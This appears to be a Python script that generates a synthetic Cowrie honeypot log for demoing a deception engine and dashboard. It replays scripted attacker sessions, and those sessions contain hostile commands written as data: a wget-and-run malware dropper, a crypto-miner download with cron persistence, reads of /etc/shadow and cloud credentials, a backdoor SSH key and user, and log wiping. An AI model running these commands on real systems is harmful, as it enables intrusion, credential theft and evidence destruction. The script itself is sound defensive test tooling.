"""Generate a SYNTHETIC Cowrie log by playing scripted attackers through the
real deception engine (with Cowrie's real filesystem class).

Use it to try the collector and dashboard without a live honeypot:

    python -m scripts.generate_demo_log
    set ACD_COWRIE_LOG=demo\\cowrie-demo.json & set ACD_DB=database\\demo.db      (Windows)
    export ACD_COWRIE_LOG=demo/cowrie-demo.json ACD_DB=database/demo.db          (Linux)
    python -m backend.event_collector --rebuild --once
    python -m dashboard.app

Every event is tagged sensor="demo-synthetic" and all IP addresses come from
the documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24).
"""

import datetime
import hashlib
import json
import random
import secrets
from pathlib import Path

from deception import engine
from tests.test_engine import FakeProtocol, FakeShell

OUT = Path(__file__).resolve().parent.parent / "demo" / "cowrie-demo.json"

HUMAN_CLIENT = "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5"
BOT_CLIENT = "SSH-2.0-libssh_0.9.6"


class Writer:
    def __init__(self, start):
        self.clock = start
        self.lines = []

    def emit(self, session, ip, eventid, **fields):
        event = {
            "eventid": eventid,
            "session": session,
            "src_ip": ip,
            "protocol": "ssh",
            "sensor": "demo-synthetic",
            "timestamp": self.clock.strftime("%Y-%m-%dT%H:%M:%S.%fZ"),
        }
        event.update(fields)
        self.lines.append(json.dumps(event))

    def wait(self, seconds):
        self.clock += datetime.timedelta(seconds=seconds)


def play(writer, ip, commands, *, client=HUMAN_CLIENT, adaptive=True, gap=(3, 12),
         failed_logins=0, password="password123", username="root", typos=()):
    """One SSH session. Returns the engine state (for honeytoken values)."""

    session = secrets.token_hex(6)
    start = writer.clock
    writer.emit(session, ip, "cowrie.session.connect", src_port=random.randint(30000, 65000), dst_port=22)
    writer.emit(session, ip, "cowrie.client.version", version=client)

    for i in range(failed_logins):
        writer.wait(random.uniform(0.5, 2) if client == BOT_CLIENT else random.uniform(2, 5))
        writer.emit(session, ip, "cowrie.login.failed", username=username, password=random.choice(
            ["123456", "admin", "root", "toor", "qwerty", "P@ssw0rd", "1234", "letmein", "ubuntu"]) + str(i))

    if password is None:
        writer.wait(1)
        writer.emit(session, ip, "cowrie.session.closed", duration=(writer.clock - start).total_seconds())
        return None

    writer.wait(1.5)
    writer.emit(session, ip, "cowrie.login.success", username=username, password=password)

    protocol = FakeProtocol(session, ip, client)
    protocol.events.dispatch = lambda eventid, fmt, **f: writer.emit(session, ip, eventid, **f)
    shell = FakeShell(protocol)

    original = engine.load_settings
    engine.load_settings = lambda p=None: {"adaptive": adaptive, "max_level": 3, "mode": "demo"}
    real_time = engine.time.time
    try:
        for line in commands:
            writer.wait(random.uniform(*gap))
            engine.time.time = lambda: writer.clock.timestamp()
            writer.emit(session, ip, "cowrie.command.input", input=line)
            engine.on_command_line(shell, line)
            if line in typos:
                writer.emit(session, ip, "cowrie.command.failed", input=line)
            if line.startswith("cd "):
                shell.cwd = protocol.fs.resolve_path(line[3:].split(";")[0].strip().replace("~", "/root"), shell.cwd)
            for word in line.split():
                if word.startswith("http://") and ("wget" in line or "curl" in line):
                    writer.emit(session, ip, "cowrie.session.file_download", url=word,
                                shasum=hashlib.sha256(word.encode()).hexdigest(),
                                outfile=f"var/lib/cowrie/downloads/{hashlib.sha256(word.encode()).hexdigest()}")
    finally:
        engine.load_settings = original
        engine.time.time = real_time

    writer.wait(random.uniform(1, 4))
    writer.emit(session, ip, "cowrie.session.closed", duration=(writer.clock - start).total_seconds())
    return protocol._acd_state


def main():
    random.seed(7)
    engine.IP_MEMORY.clear()
    w = Writer(datetime.datetime.now(datetime.timezone.utc) - datetime.timedelta(days=2))

    # 1. Hands-on credential thief, adaptive: follows the bait.
    thief = play(w, "198.51.100.23", [
        "whoami", "uname -a", "cat /proc/1/cgroup", "pws", "pwd", "ls", "cat notes.txt",
        "ls -la ~/.ssh", "cat ~/.ssh/config", "cat ~/.aws/credentials", "cat /var/www/html/.env",
        "ip a", "cat /etc/hosts", "sudo -l", "ls -la /opt/scripts", "cat /opt/scripts/db_backup.sh",
        "ls /var/backups", "head -40 /var/backups/db_backup_*.sql", "history -c", "exit",
    ], typos=("pws",))
    kit = thief.kit

    w.wait(3600 * 5)

    # 2. Same operator returns from another address and uses stolen secrets.
    play(w, "192.0.2.77", [
        "id",
        f"mysql -h {kit.db_ip} -u {kit.db_user} -p'{kit.db_password}' portal_prod",
        f"ssh -i ~/.ssh/id_rsa_backup {kit.backup_user}@{kit.backup_ip}",
        f"export AWS_ACCESS_KEY_ID={kit.aws_key_id}",
        f"aws s3 ls s3://{kit.s3_bucket}",
        "exit",
    ])

    w.wait(1800)

    # 3. Mirai-style bot: fast, scripted, malware dropper.
    play(w, "203.0.113.50", [
        "enable; system; shell; sh",
        "cat /proc/cpuinfo | grep name | wc -l",
        "uname -s -v -n -r -m",
        "cd /tmp || cd /var/run || cd /mnt; wget http://203.0.113.200/bins/x86_64; chmod 777 x86_64; ./x86_64 ssh.x86",
        "rm -rf x86_64",
    ], client=BOT_CLIENT, gap=(0.1, 0.4))

    w.wait(900)

    # 4. Brute-forcer that never gets in.
    play(w, "203.0.113.51", [], client=BOT_CLIENT, failed_logins=9, password=None)

    w.wait(2400)

    # 5. Crypto-miner operator.
    play(w, "203.0.113.60", [
        "nproc", "free -m", "ps aux | grep -i xmrig",
        "cd /dev/shm && curl -s -O http://203.0.113.201/xmrig.tar.gz && tar xzf xmrig.tar.gz",
        "./xmrig -o stratum+tcp://pool.example.net:3333 -u 4AbCdEf --donate-level 1 -B",
        "(crontab -l; echo '@reboot /dev/shm/xmrig -B') | crontab -",
        "pkill -f kdevtmpfsi", "exit",
    ], client=BOT_CLIENT, gap=(0.2, 0.8))

    w.wait(3600)

    # 6. Backdoor installer (human, adaptive).
    play(w, "198.51.100.88", [
        "w", "cat /etc/passwd", "cat /etc/shadow", "unset HISTFILE",
        "mkdir -p ~/.ssh", "echo 'ssh-rsa AAAAB3NzaC1yc2E operator@box' >> ~/.ssh/authorized_keys",
        "useradd -m -s /bin/bash sysupdate", "echo 'sysupdate:Upd4te!' | chpasswd",
        "cat ~/.bash_history", "rm -rf /var/log/auth.log", "exit",
    ])

    w.wait(3600 * 3)

    # 7-10. Baseline (static) sessions with similar attackers, for comparison.
    for ip, cmds in [
        ("198.51.100.40", ["whoami", "uname -a", "ls", "ls -la ~/.ssh", "cat ~/.aws/credentials", "ip a", "exit"]),
        ("198.51.100.41", ["id", "cat /etc/passwd", "ls /var/backups", "sudo -l", "exit"]),
        ("198.51.100.42", ["uname -a", "ls -la", "cat ~/.bash_history", "find / -name '*.sql'", "exit"]),
    ]:
        play(w, ip, cmds, adaptive=False)
        w.wait(2000)

    # 11-12. More adaptive humans for the comparison.
    for ip, cmds in [
        ("198.51.100.43", ["id", "cat /etc/passwd", "ls /var/backups", "cat /var/backups/db_backup_*.sql",
                           "sudo -l", "ls /opt", "cat /opt/scripts/db_backup.sh", "exit"]),
        ("198.51.100.44", ["uname -a", "ls -la", "cat notes.txt", "cat .bash_history", "cat .ssh/config",
                           "ls -la .ssh", "exit"]),
    ]:
        play(w, ip, cmds, adaptive=True)
        w.wait(2000)

    OUT.parent.mkdir(exist_ok=True)
    OUT.write_text("\n".join(w.lines) + "\n", encoding="utf-8")
    print(f"[+] Wrote {len(w.lines)} synthetic events to {OUT}")


if __name__ == "__main__":
    main()
